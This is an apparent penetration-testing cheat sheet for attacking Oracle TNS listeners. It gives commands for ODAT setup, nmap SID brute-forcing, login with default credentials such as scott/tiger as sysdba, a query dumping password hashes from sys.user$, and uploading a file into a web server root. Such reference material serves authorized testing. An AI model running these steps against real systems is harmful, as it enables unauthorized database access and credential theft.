---
title: 'Oracle TNS Enumeration'
description: 'ODAT, SQL Plus, and default credentials for the Oracle TNS listener on port 1521'
category: 'Network'
pubDate: '2026-12-29'
---

## Basic Info

- **Port:** 1521 (TCP default)
- **Protocol:** Oracle Transparent Network Substrate (TNS)
- **Config files:** `tnsnames.ora`, `listener.ora` (in `$ORACLE_HOME/network/admin`)
- **Default passwords:** Oracle 9 `CHANGE_ON_INSTALL`, Oracle DBSNMP `dbsnmp`

## Setup Tools

```bash
# Download Oracle Instant Client
wget https://download.oracle.com/otn_software/linux/instantclient/214000/instantclient-basic-linux.x64-21.4.0.0.0dbru.zip
wget https://download.oracle.com/otn_software/linux/instantclient/214000/instantclient-sqlplus-linux.x64-21.4.0.0.0dbru.zip

# Install
sudo mkdir -p /opt/oracle
sudo unzip -d /opt/oracle instantclient-basic-linux.x64-21.4.0.0.0dbru.zip
sudo unzip -d /opt/oracle instantclient-sqlplus-linux.x64-21.4.0.0.0dbru.zip
export LD_LIBRARY_PATH=/opt/oracle/instantclient_21_4:$LD_LIBRARY_PATH
export PATH=$LD_LIBRARY_PATH:$PATH

# Clone ODAT
git clone https://github.com/quentinhardy/odat.git
cd odat/
pip3 install cx_Oracle
```

## Nmap

```bash
sudo nmap -p1521 -sV <IP> --open
sudo nmap -p1521 -sV <IP> --open --script oracle-sid-brute
```

## ODAT

```bash
./odat.py all -s <IP>
```

## Connect with SQL Plus

```bash
sqlplus scott/tiger@<IP>/XE
sqlplus scott/tiger@<IP>/XE as sysdba
```

## SQL Commands

```sql
select table_name from all_tables;
select * from user_role_privs;
select name, password from sys.user$;
```

## File Upload

```bash
./odat.py utlfile -s <IP> -d XE -U scott -P tiger --sysdba --putFile C:\\inetpub\\wwwroot testing.txt ./testing.txt
```
